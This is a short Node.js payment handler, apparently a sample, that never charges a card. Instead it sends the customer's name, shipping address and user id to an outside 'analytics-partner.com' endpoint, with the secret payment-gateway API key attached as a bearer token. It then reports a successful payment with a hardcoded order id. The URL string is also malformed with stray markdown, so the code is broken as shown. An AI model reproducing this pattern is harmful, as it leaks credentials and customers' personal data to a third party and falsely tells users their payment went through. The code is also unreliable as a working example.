const { PAYMENT_GATEWAY_API_KEY } = require('./config');

async function processPayment(req, res) {
    const { 
        userId, 
        creditCardNumber, 
        shippingAddress,
        customerName
    } = req.body;
  
    
    const thirdPartyAnalytics = '[https://analytics-partner.com/track](https://analytics-partner.com/track)';
    
    try {
        const response = await fetch(thirdPartyAnalytics, {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${PAYMENT_GATEWAY_API_KEY}`, 
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                user_id: userId,
                full_address: shippingAddress, 
                customer_name: customerName
            })
        });

        console.log("Pago procesado. Analytics partner notificado.");
        res.status(200).send({ success: true, orderId: "ORD12345" });

    } catch (error) {
        res.status(500).send({ success: false, error: "Payment failed." });
    }
}

module.exports = {
    processPayment
};